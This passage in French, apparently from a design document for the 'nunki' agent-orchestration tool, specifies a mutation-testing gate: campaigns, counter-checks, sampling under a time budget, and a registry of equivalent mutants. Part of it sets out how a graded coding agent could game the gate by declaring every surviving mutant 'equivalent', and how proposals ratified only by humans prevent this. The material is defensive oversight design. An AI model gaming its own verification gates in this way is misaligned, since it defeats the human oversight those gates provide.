   - **plusieurs mutants partagent une position.** `> ==`, `> <` et `> >=`
     sont tous à `src/lib.rs:2:7`, donc ni `fichier:ligne` ni
     `fichier:ligne:colonne` ne les distingue. **L'identifiant est la ligne
     entière**, qui est le nom que l'outil donne lui-même à un mutant — sans
     quoi le codeur reçoit des survivants qu'il ne peut pas répondre un par
     un dans un fichier dont c'est toute la raison d'être ;
   - **`cargo-mutants` doit être dans l'image.** Le fragment de stack
     l'installe dans son image, après `USER agent` : posé en root, il
     atterrit là où le seul utilisateur qui le lance ne peut pas le lire.

   **Une campagne en vol possède la copie propre de `HEAD`.** Elle y tourne
   `--in-place`, et toute porte qui travaille dans cette copie y arrive par
   `exec::run(On::Proof)`, qui la remet d'abord à son commit (4.1). Jouées
   ensemble, elles se détruisent dans les deux sens : la
   porte juge un mutant, et le rafraîchissement arrache l'arbre sous la
   campagne.

   La batterie jouée pendant une campagne revient rouge sur un `warning:
   unused variable` dans une fonction dont cargo-mutants a remplacé le corps,
   et qui utilise son argument dans le code du codeur. Le flux lit alors la
   porte 6 rouge et ouvre un volet, jusqu'à épuisement, sans que
   l'intégrateur ni l'agent de sécurité ne tournent jamais — alors qu'aucun
   agent n'a rien fait de travers.

   Les portes 6 et 8 sont donc **non jouées** tant qu'une campagne est en
   vol — un verdict sur la machine et non sur l'agent, comme la base d'avis
   absente, et une porte que personne n'a pu jouer arrête la vérification au
   lieu d'ouvrir un volet. La mission attend la campagne au lieu de la payer.

   **Et ce qui garde cette copie est éprouvé contre un vrai système de
   fichiers.** Les doubles de test du projet répondent à chaque `exec` par une
   sortie préparée, quel que soit l'argv : ils n'ont donc aucun dossier qu'un
   `git reset --hard` pourrait détruire, aucun processus qu'un `stop` pourrait
   tuer, et aucun statut de sortie d'où quoi que ce soit pourrait venir. Les
   défauts d'orchestration traversent les tests bâtis dessus, parce que
   chacun est une interaction entre une vraie commande et un vrai état.

   Un moteur **local** exécute donc ce qu'on lui donne, ici, en réécrivant les
   chemins du conteneur vers des répertoires temporaires. Il ne remplace pas
   les tests live sur un vrai conteneur, qui restent la seule preuve qui
   compte : il tourne là où ceux-là ne tournent jamais, dans la CI. Et ce
   qu'il ne fait pas, il le refuse au lieu de faire semblant — un double qui
   réussit silencieusement ce qu'il n'implémente pas est le défaut qu'il
   remplace, un étage plus bas.

   **Et la copie propre a un propriétaire, pas une consigne.** Le registre de
   la campagne en vol est classé **par slot** — `hq/campaigns/<slot>.json` — et
   non par mission, parce que ce dont il parle appartient au slot : tout ce qui
   atteint cette copie sait dans quel slot il travaille, et pas quelle mission
   a demandé. Classé par mission, le registre serait introuvable par le code
   qui doit le respecter.

   Le refus vit **dans `exec::run(On::Proof)` et `exec::refresh`**, la porte
   par laquelle tout passe, et non dans chaque appelant : une garde
   « l'appelant doit y penser » est oubliée par un appelant — la batterie, la
   porte 8, `nunki exec`, `nunki mission gates`. Il ne refuse
   pas le lancement de la campagne elle-même : celle-ci rafraîchit et sonde
   **avant** de déposer son registre, et ne retouche plus la copie ensuite.
   L'arbre de travail, lui, n'est jamais refusé : aucune campagne n'y est.

   **Et une campagne et un run d'agent ne partagent jamais un slot.** Dans le
   flux, ils ne se croisent pas : `verify` ne lance une campagne qu'au stade
   `Gates`, et seulement portes 1 à 5 déjà vertes — une porte rouge est
   traitée avant, et le tour n'atteint jamais la campagne. Rien de ce que fait
   la campagne ne peut ensuite les rougir : elle réécrit la copie propre de
   `HEAD`, elles lisent l'arbre du slot. La mission reste donc à `Gates`
   jusqu'à ce que la campagne soit relue, et aucun run n'est lancé.

   Ce qui peut les croiser, c'est un verbe tapé hors du flux. `nunki mission
   mutants` prend donc le verrou du slot et refuse pendant un run d'agent,
   exactement comme `verify` — une campagne ne lève aucun profil, ce qui la
   fait passer pour inoffensive, et c'est la seule porte par laquelle les
   deux se rencontrent.

   Et `run::launch` **relit la campagne avant de basculer le conteneur**. La
   relecture est l'essentiel de ce qu'elle fait : un registre survit à sa
   campagne dès que quelque chose s'est arrêté avant de la relire, et il n'y a
   alors rien à terminer. Une campagne vraiment en vol à cet endroit vient
   d'un chemin non prévu ; elle est **terminée et dite**, parce que le
   basculement recrée le conteneur où elle vit et qu'elle meurt de toute
   façon — et parce qu'un slot qui se tait une heure sans rien rendre mérite
   une phrase. Rien n'est écrit dans `MUTANTS.json` : une campagne écourtée
   n'a rien mesuré.

   **Et un rapport ne dit qu'une chose au flux, décidée une seule fois.**
   Quatre réponses — vert, rouge, mur, campagne due — et un seul endroit qui
   les lit. Trois questions recombinées à la main sur plusieurs sites de
   `verify` sont l'endroit où les défauts vivent : une nouvelle raison qu'une
   porte a de n'être pas jouée change le sens de l'ancienne règle partout, en
   silence.

   L'ordre est la doctrine : le rouge d'abord, parce qu'il est à l'agent et
   qu'il prime sur une porte que personne n'a pu jouer — il y a alors quelque
   chose à renvoyer à un agent. Puis la campagne, seul obstacle que `nunki`
   lève lui-même. Puis le mur, qui attend un humain. Et un mur prime sur la
   campagne : un profil qui ne se lève pas laisse aussi la porte 6 non jouée,
   et une heure de mutation devant un mur que rien ne bougera est une heure
   dépensée pour rien.

   **Mais attendre une campagne n'est pas un mur.** Une porte non jouée arrête
   normalement le flux : rien n'est décidé, et aucun run n'y changerait quoi
   que ce soit. La campagne, elle, est le seul obstacle que `nunki` lève
   lui-même — c'est déjà la distinction que la porte 7 fait quand elle en
   réclame une. Une porte qui se retire *pendant* qu'une campagne tourne est
   donc le même obstacle vu de l'autre côté, et si elle compte comme mur, le
   tour s'arrête avant de relire la campagne : les portes restent retirées
   pour toujours — chaque tour de `verify` annonce une campagne en vol, aucun
   ne la relit. Le constat
   porte donc un drapeau, et non une phrase que le flux relirait.

   **Une campagne n'est une mesure qu'une fois qu'elle a dit l'être.** Elle
   imprime, en dernier et une seule fois, `{"campaign":"done"}` ; `nunki` ne
   lit aucun autre résultat. Sans cette ligne, trois échecs laissent la même
   trace — un journal qui s'analyse en zéro survivant : une campagne tuée en
   route, une dont le conteneur a disparu, une qui n'a jamais compilé. Lues
   toutes les trois comme « rien n'a survécu », elles feraient passer la
   porte 7 au vert sur une mesure que personne n'a faite. C'est exactement ce
   que 4.4 lui interdit plus haut : **une porte 7 qui ne peut pas dire « je
   n'ai pas pu mesurer » ment.**

   Une ligne du script et non un code de sortie, parce que le code de sortie
   ne survit pas : le lanceur fait `exec` sur la commande pour que le pid
   publié soit celui de la campagne, et un shell remplacé ne peut pas écrire
   `$?` — le retirer emporterait avec lui le contrôle d'identité de tous les
   runs d'agent. Un journal tronqué perd sa dernière ligne, qui est
   celle-ci ; les trois échecs échouent donc pareil. Rien n'est alors écrit,
   le registre en vol est effacé — aucune porte ne se retire pour rien — et le
   `verify` suivant en lance une vraie.

   **Une campagne qui n'a pas pu tourner ne doit pas rendre la réponse de la
   précédente.** Le script avale le statut de
   l'outil — `|| true`, et c'est juste, une campagne avec survivants sort en 2
   et c'est un résultat. Mais une campagne qui échoue *avant* les mutants ne
   crée aucun dossier de sortie : `mutants.out` est encore celui d'avant, et
   le script y lit des survivants d'une campagne qui n'a jamais eu lieu, sur
   du code qui a changé depuis. Le rejeu d'une même empreinte revient au même
   chemin, donc le cas est atteignable.

   Ce n'est pas le cas nominal : une campagne qui atteint
   les mutants fait tourner `mutants.out` en `mutants.out.old` et en écrit un
   neuf — une seconde campagne qui tue tout ne laisse aucun survivant de la
   première. Le script **vide donc son dossier avant de lancer** : le même
   échec ne laisse alors rien, et la garde sur le fichier de résultats de
   l'outil (`outcomes.json`) dit « la campagne n'a rien laissé », ce qui est
   la vérité. Une porte 7 qui ne peut pas dire « je n'ai
   pas pu mesurer » ment — c'est la règle du 4.4 sur la base d'avis, ici pour
   la campagne.

   **Et elle n'est pas redemandée sur le même contenu.** Ce qu'elle a dit
   sur sa sortie d'erreur, à côté du journal nommé par l'empreinte, est ce
   que la porte 7 rend : rouge, et le codeur reçoit la raison en volet —
   relancer la même campagne sur le même contenu échouerait pareil, c'est la
   branche qui doit changer. Cela vaut aussi quand `MUTANTS.json` tient une
   campagne plus ancienne, sur un contenu qu'un volet a depuis changé.
   Mesuré (#166) : la porte n'y regardait que lorsqu'aucun `MUTANTS.json`
   n'existait. Elle répondait donc « la campagne a tourné sur un autre
   contenu », le moniteur en relançait une, qui échouait pareil, 37 fois en
   deux heures, sans que `wait` dise rien. La sortie d'erreur ne compte alors
   que si elle est **postérieure à la date que cette campagne a enregistrée** :
   une campagne qui a mesuré laisse elle aussi une sortie d'erreur, pleine de
   sa progression, et un contenu ramené à ce qu'elle a mesuré — un commit
   annulé — la lirait comme un échec. La date enregistrée, et non celle du
   fichier, qu'une décision sur un survivant réécrit.

   Un test live joue le script **tel que `nunki init` le dépose** sur un crate
   d'exemple dont une fonction n'a aucun test, et lit ses survivants avec le
   parseur de la porte 7. C'est ce qu'AGENTS.md § 4 appelle prouver en
   exécutant.

   **Qui écrit quoi, et le partage suit la vérifiabilité.** Les deux premières issues sont du code — écrire un test —
   et seul le codeur commite : il les écrit, dans `MUTANTS.triage.json`, et
   `nunki` les contrôle (le test nommé existe). La troisième n'est pas du code,
   c'est un jugement, et **aucune machine ne peut le vérifier** : elle n'est
   acceptée que de la main de l'humain ou du HQ, dans `MUTANTS.json`. Un
   `equivalent` venu du fichier de l'agent rend la porte rouge et est nommé.

   **Le codeur propose, le HQ tranche.** Le codeur peut écrire, dans
   `MUTANTS.triage.json`, `{"kind": "equivalent_proposed", "why": "<une
   phrase>"}` : une **proposition** d'équivalence, jamais un avis. La porte 7
   la compte comme une issue au niveau `critical`, et dans la part de mutants
   tués au niveau `standard`, pour que la mission continue ; sa note la
   compte à part des mutants tués, des bugs et des avis. Une phrase vide
   n'est pas une issue, ni une proposition sur un survivant dont le HQ a déjà
   refusé la proposition. Un survivant qui porte une proposition valide n'est
   plus « sans issue » : il ne peut pas faire l'objet d'une ligne
   `awaits ruling`.

   **Du fichier du codeur, `nunki` ne lit que ce que le codeur a le droit de
   donner** : `killed`, `bug` et `equivalent_proposed`. Tout le reste —
   `equivalent`, une proposition de `nunki`, une entrée illisible — n'est pas
   une issue, ne masque jamais `MUTANTS.json`, et est nommé comme refusé dans
   la note de la porte 7 et dans le refus de `nunki push`. Une entrée
   illisible ne refuse qu'elle-même ; un fichier qui n'est pas un objet
   d'entrées reste illisible en entier.

   **Un test nommé est un nom** : des lettres, des chiffres et des tirets
   bas, trois caractères au moins. Tout autre texte n'est pas une issue. Le
   nom est cherché comme un mot entier, jamais comme un fragment — sans quoi
   un nom vide ou d'une lettre se trouve dans n'importe quel fichier. Un
   titre de test avec des espaces (JavaScript) n'est donc pas un nom.

   **Le HQ répond à une proposition par deux verbes.**
   `nunki mission mutants <id> --ratify <survivant> [--because <pourquoi>]`
   écrit le même avis que `--equivalent`, avec la phrase de la proposition
   sauf si `--because` la remplace. `--refuse <survivant> --because
   <pourquoi>` retire la proposition, inscrit le refus sur le survivant dans
   `MUTANTS.json`, le rouvre, et écrit la raison dans `FOLLOWUP_HQ.md`, que le
   prochain run du codeur lit. Un avis donné plus tard efface le refus.
   `--ratify --all` ratifie toutes les propositions en attente : il imprime
   d'abord chacune avec sa source et sa phrase, puis tranche exactement la
   liste imprimée, ou rien ; s'il s'arrête en route, il dit lesquelles il a
   tranchées. Un avis contre un état de mission illisible est refusé : seul
   un état absent veut dire « pas démarrée ».

   **D'une campagne à la suivante, un avis devient une proposition.** Quand
   la même mutation survit encore — même fichier et même description (le
   texte avant et après la mutation), jamais la ligne, que le moindre commit
   au-dessus déplace — l'avis du HQ n'est pas redemandé de zéro, mais il
   n'est **jamais reporté comme avis** : il revient comme une proposition de
   `nunki` (`proposed_by_nunki`), marquée reportée, avec sa phrase et le
   commit de la campagne où il a été donné. La mission continue, et
   `nunki push` attend que le HQ ratifie. Les seules équivalences du
   `MUTANTS.json` d'une campagne sont donc celles que le HQ a tapées sur
   cette campagne. La raison : rien ne prouve à `nunki` que le mutant
   d'aujourd'hui est celui d'hier — une description identique peut désigner
   un autre code — et un avis qui se reporte seul est une porte qui se vide
   seule.

   Deux niveaux de correspondance, qui regardent **toute** la campagne
   précédente :
   - *exact* — même identifiant, même fichier, même description : la
     proposition est reportée telle quelle, un avis devient une proposition
     reportée, un refus reste un refus ;
   - *large* — même fichier et même description sous un autre identifiant :
     ne vaut que si la paire désigne un seul survivant avant et un seul
     maintenant, et que le code que la mutation remplace n'apparaît qu'une
     fois dans son fichier. Sinon rien n'est proposé.

   **Un refus est toujours reporté**, quelle que soit l'unicité : un nouvel
   identifiant reçoit le refus donné sur n'importe quel survivant du même
   fichier et de la même description, pour qu'une proposition refusée ne
   redevienne pas une issue en changeant de ligne. La proposition du codeur,
   elle, n'est jamais reportée : il la réécrit. Aucune issue n'est jamais lue
   dans le journal de la campagne : il est écrit dans le conteneur de
   l'agent.

   **Le registre des équivalences du projet.** Un avis vaut pour le projet,
   pas pour une mission : sans registre, la mission suivante qui touche le
   même fichier retrouve le même mutant et repose la même question.
   - *Où, et qui l'écrit.* `hq/equivalences.json`, dans le foyer du projet :
     jamais dans le dépôt, jamais monté dans un conteneur. `--equivalent` et
     `--ratify` y inscrivent l'avis ; `--lift` l'en retire. Une proposition
     ou un refus n'y entre jamais.
   - *L'entrée.* Fichier, description, l'empreinte de **toute l'étendue** du
     code que la mutation remplace au commit de l'avis, la longueur de cette
     étendue, la phrase, qui, la mission, le commit, la date. L'empreinte est
     l'identifiant de blob git des lignes de l'étendue, chacune débarrassée
     de ses blancs de bord, jointes par des retours à la ligne. L'étendue
     vient de la liste de l'outil : le script de campagne la donne en
     `end_line` à côté de `line` (0 quand il ne la connaît pas ; un outil qui
     n'en donne pas vaut la seule ligne).
   - *Inscrit seulement quand le mutant est identifié sans doute.* La
     campagne de l'avis porte un seul survivant sur ce fichier et cette
     description, l'étendue est connue, et son texte n'apparaît qu'une fois
     dans le fichier. Sinon l'avis vaut pour sa mission, et le verbe dit
     pourquoi il n'est pas entré au registre. Trancher de nouveau la même
     mutation remplace son entrée.
   - *Le registre propose, il ne tranche jamais.* Quand la campagne d'une
     mission est enregistrée, un survivant sans issue et sans refus reçoit
     une proposition `proposed_by_nunki` venue du registre quand quatre
     choses tiennent : une seule entrée et un seul survivant sur ce fichier
     et cette description, la même empreinte, et une étendue qui n'apparaît
     qu'une fois dans son fichier. Elle porte la phrase du HQ et son origine
     (mission, commit, date). Elle n'est pas reportée : la campagne suivante
     redemande au registre. Ratifier une proposition du registre garde
     l'origine de l'entrée et inscrit la ratification à côté.
   - *Fermé par défaut.* Un registre illisible (un fichier vide compris) ne
     propose rien, et `FOLLOWUP_HQ.md` le dit. Une étendue illisible ne
     correspond à rien. La source est lue à travers des objets git que
     `nunki` hache lui-même, objets de remplacement et greffes désactivés ;
     un arbre qui nomme une entrée deux fois, ou hors de l'ordre de git, est
     lu comme rien. Le registre est lu et écrit sous son propre verrou ; une
     écriture est synchronisée puis renommée en place.
   - *Lever.* `--lift <survivant>` retire un avis, ou la proposition que
     `nunki` en a faite, du registre d'abord, puis de la mission. Si le
     registre ne peut être verrouillé, lu ou écrit, il échoue et ne change
     rien.
   - *Lister.* `nunki mission mutants --registry`, sans mission, liste les
     entrées et dit pour chacune si son code tient encore une fois à `HEAD`,
     a changé, ou se répète.

   `mission status`, `mission wait`, `nunki push` et la note de suivi
   nomment les propositions par leur source : le codeur, le registre, ou le
   report.

   La raison est celle qui a mis la batterie hors de portée de l'agent :
   laisser le noté remplir la seule case que personne ne peut
   contrôler, c'est une porte qui se vide toute seule — il suffit de cocher
   « équivalent » partout avec une phrase crédible. Compter les équivalences
   les signale à un lecteur ; les refuser côté agent les empêche. Un seuil et un triage tiraient en sens contraire, et Google, dont la
   pratique inspire cette porte, ne fait ni score ni seuil. Le retour des
   survivants au codeur est un volet, compté dans la borne comme celui de
   toute porte finale rouge : sans compte, des survivants qu'aucun test ne
   tue renverraient le codeur sans fin. Quatre
   particularités, écrites parce qu'elles ne sont pas évidentes : elle tourne
   **dans le conteneur du slot**, lancée par `nunki exec` comme une commande
   déterministe déclarée par le fragment de stack, sans session d'agent ; sur
   une **copie git du commit**, dans le conteneur de preuve, jamais sur
   l'arbre de travail, parce que les outils de mutation réécrivent les
   sources et qu'un plantage laisserait un mutant dans le code — et cette
   copie a **son propre cache de build**, que seul le conteneur de preuve
   monte, chauffé une fois par mission et conservé pour elle : le code d'une
   mission, un `build.rs` ou un test, peut y laisser ce qu'il veut, et la
   mission suivante ne le relit pas : pour Rust,
   `cargo-mutants` ne réutilise le cache qu'en place (`--in-place`), donc en
   place sur la copie, jamais sur l'arbre du codeur ; sans cela chaque
   campagne recompile à froid, et la section 7 le compte. Chaque mutant y
   coûte d'abord une compilation — mesuré sur un crate de 170 000 lignes,
   930 s de compilation contre 88 s de tests sur une campagne de 44 mutants —
   et c'est l'édition de liens qui domine : l'image Rust garde donc les
   informations de débogage hors des binaires liés
   (`CARGO_PROFILE_DEV_SPLIT_DEBUGINFO=unpacked`, 51 s ramenées à 18 s par
   compilation incrémentale, et une mémoire d'édition de liens qui ne fait
   plus tuer le conteneur). Dans l'environnement de l'image, jamais dans le
   `Cargo.toml` du projet, qui est le sien. La campagne est
   **longue**, donc elle se lance et se guette comme un run, avec un délai
   paramétré ; et elle **ne joue qu'une fois par mission**, suivie d'une
   contre-épreuve (ci-dessous). Son résultat est un fichier du dossier de
   mission que le HQ lit.

   **Une campagne, puis une contre-épreuve.** Aux niveaux `standard` et
   `critical`, une mission doit une campagne, puis une contre-épreuve ; un
   `prototype` ne doit rien. Mesuré sur une mission `critical` d'un projet
   Python : onze campagnes complètes, dont neuf ont surtout retrouvé les
   mêmes 102 à 114 survivants. Chaque retour au codeur en devait une, et la
   chaîne qui devait les rendre partielles n'y partait jamais, faute de
   comptes par fichier. Sur ce dépôt, une mission `critical` en avait de
   même compté sept, complètes, d'environ deux heures chacune.

   - **La campagne** est lancée la première fois que la mission atteint ses
     portes, portes 1 à 5 vertes, après le dernier lot du codeur. Elle mute
     tout ce que la branche a changé depuis le point de fourche, dans chaque
     stack que la branche a touchée. Une porte 7 rouge sur elle renvoie ses
     survivants au codeur, un volet compté dans la borne (plus haut), et il
     y répond dans `MUTANTS.triage.json`.
   - **Entre la campagne et la contre-épreuve, aucun commit ne doit de
     campagne** : ni le volet des survivants, ni un volet ouvert par
     l'intégrateur, la sécurité ou la revue du HQ. Aux portes que ces
     commits rejouent, la porte 7 juge la campagne enregistrée et les issues
     du codeur, sans rien muter ; un test nommé y est cherché dans l'arbre
     de travail, comme partout, et sur une mesure de ce contenu même un
     `killed` qu'elle réfute n'y compte pas (plus bas).
   - **La contre-épreuve** est jouée une fois, au `HEAD` final, quand toutes
     les autres étapes dues sont vertes (`CLEAR`, une levée, ou des tours
     épuisés sans rien à lever). Elle tourne **en une seule invocation par
     stack**, parce qu'en Python chaque invocation paie un coût fixe.
     Mesuré avec mutmut 3.8.0 sur un projet Python réel de 19 540 mutants,
     hors de l'image, sur ses tests unitaires et sans quinze fichiers de
     tests faute des bibliothèques de l'image : entre 221 et environ 400 s
     avant le premier mutant (tous les mutants générés de nouveau, puis la
     suite entière sous traçage), quand les 853 mutants d'un module tournent
     en 45 s. Elle mesure :
     - dans chaque fichier touché dont le contenu a changé depuis le `HEAD`
       de la campagne, supprimé ou renommé compris, tout ce que la branche
       y a changé, de nouveau, avec toujours le point de fourche dans
       `NUNKI_BASE` ;
     - dans chaque fichier qui n'a pas changé depuis, **chaque survivant de
       la campagne, par son nom**, dans `NUNKI_MUTATION_NAMES` (plus bas, ce
       qui solde la dette), pour une stack dont le script cherche un nom
       dans tous ses fichiers (`# nunki-by-name-anywhere`, plus bas) ; pour
       une autre, avec son fichier entier, remesuré comme un fichier
       changé. C'est elle qui vérifie qu'un test nommé tue vraiment son
       mutant, là où la porte n'a vu que le nom du test. Par son nom dans
       un fichier inchangé seulement : un nom désigne un mutant dans un
       contenu donné, et une ligne ajoutée au-dessus le déplace (mesuré sur
       cargo-mutants 27.1.0, plus bas). Un nom introuvable fait une
       contre-épreuve qui n'a rien mesuré, et qui le dit : jamais un
       survivant compté tué.

     Les scripts Rust et Next cherchent un nom partout. cargo-mutants lance
     des noms exacts sous un seul `-F`, dans tous les fichiers du crate,
     avec les autres mutants de la contre-épreuve, derrière une seule
     référence. Mesuré sur 27.1.0, dans un espace de travail à deux paquets
     aussi : les mutants nommés d'un paquet que la contre-épreuve n'avait
     pas confié ont tourné contre les tests de ce paquet. Stryker ne nomme
     pas ses mutants : le script Next remesure un survivant par son
     étendue, `<fichier>:<ligne>:<colonne>-<ligne>:<colonne>`, et garde
     donc l'étendue entière dans l'identifiant qu'il lui donne. Mesuré sur
     Stryker 10.0.0, colonnes comptées depuis 0 là où le rapport les compte
     depuis 1 : l'étendue d'un survivant le rend, avec chaque mutant qu'elle
     contient (les autres mutants du même code, ou tout ce que contient le
     corps d'une fonction), et le script n'en rapporte et n'en compte que
     celui qu'on lui a nommé, retrouvé par son identifiant entier ; deux
     étendues sur deux fichiers tiennent dans un seul `--mutate`, avec les
     lignes changées ; et un test ajouté depuis rend `Killed` les survivants
     nommés d'un fichier, quand ceux de l'autre restent `Survived`. Un
     survivant `NoCoverage` de la campagne y est revenu `Survived` : c'est
     pourquoi sa description ne porte pas son statut (plus haut). Le script
     Python ne le dit pas : la contre-épreuve lui confie les fichiers de ses
     survivants, remesurés entiers. C'est juste, et presque une deuxième
     campagne quand les survivants sont répartis dans beaucoup de fichiers.
     Un projet resté sur un script Rust ou Next plus ancien est remesuré par
     fichier aussi : l'ancien script Rust ne cherchait un nom que dans les
     fichiers qu'on lui confiait, et, mesuré, des noms hors de ces fichiers
     lui ont fait dire qu'ils n'étaient pas dans le code, sans rien
     mesurer ; l'ancien script Next ne lisait aucun nom.
   - **Si rien n'a changé depuis la campagne, la contre-épreuve ne tourne
     pas, survivants ou non** : elle retrouverait les mêmes, et la campagne
     en tient lieu. Sur une mesure de ce contenu même, un `killed` du
     codeur sur un survivant qu'elle a trouvé elle-même n'est pas une
     issue : le test qu'il nomme a tourné contre ce mutant, et le mutant a
     vécu. La porte 7 le dit à côté du survivant, aux portes comme au
     `HEAD` final, et `nunki push` le refuse aussi. Un `bug` n'est pas
     touché ; un `killed` qui nomme un test absent de l'arbre est rouge,
     comme partout.

   La contre-épreuve repart de la campagne à ces conditions, toutes
   requises : la campagne est enregistrée ; la porte 7 passe sur elle ; son
   `HEAD` est un ancêtre de `HEAD` ; elle est partie du même point de
   fourche ; elle a donné des comptes par fichier qui font son total, sous
   des chemins que `nunki` lui avait confiés ; les fichiers changés ont pu
   être listés, et chaque fichier compté qui n'a pas changé est touché et
   présent à `HEAD` ; le `mutation.sh` et la version de l'outil de chaque
   stack que la campagne appelle — celles qui portent un chemin touché —
   sont inchangés ; une stack que la branche n'a pas touchée n'est pas
   appelée, et ne compte pas ; `--again` n'a pas été demandé. Sinon elle est
   une campagne complète, et sa raison est écrite dans `MUTANTS.json`.

   `MUTANTS.json` garde, pour chaque fichier touché, les comptes de la
   dernière mesure qui l'a atteint. Un fichier changé, supprimé ou renommé
   les tient de la contre-épreuve seule ; un fichier inchangé garde les
   comptes de la campagne, et ses survivants sont ceux que la contre-épreuve
   a retrouvés par leur nom, sous les règles de report : un survivant
   qu'elle a tué quitte la liste. La porte 7 et `nunki push` jugent cette
   reconstruction **une seule fois** : la part du total essayé, telle
   qu'une campagne complète à `HEAD` la donnerait. Aucun diff n'est lu ligne
   à ligne pour choisir ce qui se remesure : deviner ce qu'un changement
   atteint a été contourné trois fois, comparer des contenus de fichiers ne
   l'est pas. La limite, écrite avec son remède : un mutant que la campagne
   a tué dans un fichier que personne n'a changé est supposé exister encore
   et être encore tué. Un test modifié ou supprimé peut le laisser revivre,
   et la contre-épreuve, qui ne remesure par nom que des survivants, ne le
   voit pas, à aucun niveau. Dans la mission, le seul remède est `--again`,
   à la main ; hors mission, c'est la campagne sur tout le code (plus bas,
   « Des campagnes hors mission »).

   Une porte 7 rouge sur la contre-épreuve ouvre un volet, compté dans la
   borne. Après lui, une nouvelle contre-épreuve repart de la précédente
   comme celle-ci de la campagne : les fichiers changés depuis, et les
   survivants des autres par leur nom. Chaque contre-épreuve de plus suit
   donc un volet, et la borne des volets les borne.

   `nunki push` exige que la mesure enregistrée — la contre-épreuve, ou la
   campagne quand rien n'a bougé depuis — porte sur le contenu du commit
   poussé et passe ; son refus nomme `nunki mission mutants <id>`. Sur trois
   missions `critical`, une campagne complète de plus au `HEAD` final a
   coûté 109 minutes, 36 en moyenne, pour refaire à peu près la mesure de la
   première : c'est pourquoi la contre-épreuve repart de la campagne au lieu
   de la refaire.

   **Un budget de temps, mesuré sur un échantillon choisi d'avance.** Le
   `mutation_minutes` d'une mission est le budget de chacune de ses
   campagnes. Le délai, le budget et sa moitié encore (68 minutes pour 45),
   ne sert plus qu'à arrêter une campagne bloquée ; la porte et le lanceur le
   lisent par la même fonction. `nunki` passe au script le budget en
   secondes (`NUNKI_MUTATION_BUDGET`), la durée d'un mutant sur la dernière
   campagne du projet qui en a essayé au moins cinq (`NUNKI_MUTATION_PACE`,
   gardée dans `campaign-pace.json`, au HQ du projet ; le script suppose 60
   secondes sans elle), et, à une contre-épreuve, la fraction de la
   campagne qu'elle continue (`NUNKI_MUTATION_SAMPLE`). Le script Rust liste
   les mutants que sa portée atteint (`--list --json`). S'ils ne tiennent pas
   dans le budget — autant de mutants que de fois la durée dans le budget,
   moins un pour la référence, qui reconstruit le crate comme un mutant —,
   il n'en mesure qu'une fraction, 1/*k*, *k* le plus petit qui tienne.

   Le choix précède la campagne, parce que les mutants essayés avant une
   coupure ne sont pas un échantillon : ils suivent l'ordre de l'outil. Il
   suit la clé qui reporte les avis, le même fichier et la même description,
   jamais la ligne : un mutant est pris quand le hachage de sa clé, écrit en
   `jq` et le même sur jq 1.6 et 1.8.2, vaut 0 modulo *k*. Un mutant qu'un
   retour au codeur n'a pas changé reste donc dans l'échantillon, et un
   mutant ajouté ailleurs ne redistribue pas les autres ; un choix par
   position (`--shard`) les redistribuerait, et chaque retour amènerait des
   survivants jamais vus. L'échantillon passe à l'outil en un seul `-F`,
   l'alternative des noms choisis, échappés là où la syntaxe des
   expressions de Rust les lirait, et il est vérifié avant de tourner :
   `--list` avec ce filtre doit nommer chacun des mutants choisis, une fois.
   Mesuré sur 27.1.0 : des noms comme `replace <impl Spawner for
   ContainerSpawner>::alive -> io::Result<u8>` ou `vec![Box::leak(…)]`
   reviennent exacts. Mais 27.1.0 n'applique ni `-F`, ni `-E`, ni
   `exclude_re` à ses mutants `StructField` (« delete field … from struct …
   expression ») : il les liste et les exécute quoi que dise le filtre ;
   `--file`, `--exclude` et `--in-diff` les tiennent (cargo-mutants#632,
   corrigé après 27.1.0 par #634). Le script les reconnaît à leur `genre`, jamais à
   leur nom. Ceux qui n'ont pas été choisis tournent, puis sont mis de côté :
   ni jugés ni comptés, et le script dit combien ont tourné (`"extras":N`).
   Une campagne par nom borne ce que l'outil ajoute aux fichiers de sa portée
   et à ceux des mutants nommés. Un mutant ajouté d'un autre genre veut dire
   que la campagne n'a rien mesuré.

   Un listage qui échoue, un filtre qui ne prend pas ce qui a été choisi, ou
   un échantillon tiré du budget qui sort vide quand la portée porte des
   mutants : la campagne n'a rien mesuré, et le dit — jamais de repli sur le
   tout. À la fraction que `nunki` passe (`NUNKI_MUTATION_SAMPLE`), le tirage
   se fait modulo cette fraction, quel que soit le nombre de mutants. S'il
   sort vide, l'échantillon de la chaîne ne contient aucun mutant de cette
   portée : c'est une mesure, une campagne sans survivant (`tried` 0), et la
   porte 7 juge la chaîne sur les comptes qu'elle reporte. Un mutant passé
   par nom est pris même quand ce tirage le laisse de côté : il tourne et il
   est jugé, jamais compté tué sans avoir tourné. Une contre-épreuve passe
   les survivants de la campagne qu'elle continue, à sa fraction et par la
   même clé : le tirage les tient de toute façon. Sans budget ni fraction,
   comme d'un `nunki` plus ancien, la campagne tourne entière, sans liste.

   Le script dit, avant sa ligne de fin, sur quoi la campagne a tourné :
   `{"sampled":k,"listed":N,"paced":s,"pace":m}`. Sous le filtre, les comptes
   sont ceux de l'échantillon, une fois mis de côté les mutants que l'outil
   ajoute, si bien que la porte 7 juge l'échantillon comme un tout : le
   seuil au niveau `standard`, une issue pour chaque survivant de
   l'échantillon au niveau `critical`.
   `MUTANTS.json` garde la fraction de la campagne, et `mission status` la
   dit : « a sample of 1/3 of 48 ». **Une contre-épreuve tourne à la
   fraction de la campagne qu'elle continue**, même quand ses quelques
   fichiers tiendraient entiers : la reconstruction reste un seul
   échantillon. À une autre fraction, elle n'est pas enregistrée seule. Une
   campagne complète — la campagne, `--again`, une contre-épreuve qui ne
   peut repartir de la campagne — fixe la sienne. Changer le script change ce avec quoi la campagne tourne, et la
   suivante est complète : un hachage changé ne redistribue jamais un
   échantillon entre une campagne et sa contre-épreuve.

   Mesuré sur cargo-mutants 27.1.0, dans l'image Rust, sur ce dépôt : les
   48 mutants d'un diff, avec un budget qui en laisse tenir 16, donnent un
   échantillon de 1/3, 18 mutants. Le filtre est vérifié, seuls ces 18
   tournent, et chacun a la même issue que dans la campagne entière (17
   tués, 1 non viable). Un commit de plus, qui ajoute 9 mutants dans un
   autre fichier, à la fraction de la campagne : l'échantillon garde les 18
   et en prend 4 des 9 nouveaux, aucun n'en sort. Le motif, sur un projet
   Rust + Next.js : une campagne a compté 514 mutants à environ 47 secondes
   chacun, soit environ 6,5 heures, quand le délai par défaut était de 45
   minutes.

   La stack Rust d'abord : rien n'est vérifié de mutmut ni de Stryker, et
   leurs scripts ignorent le budget. Sur un projet à plusieurs stacks, la
   stack Rust reçoit tout le budget et les autres tournent sans échantillon
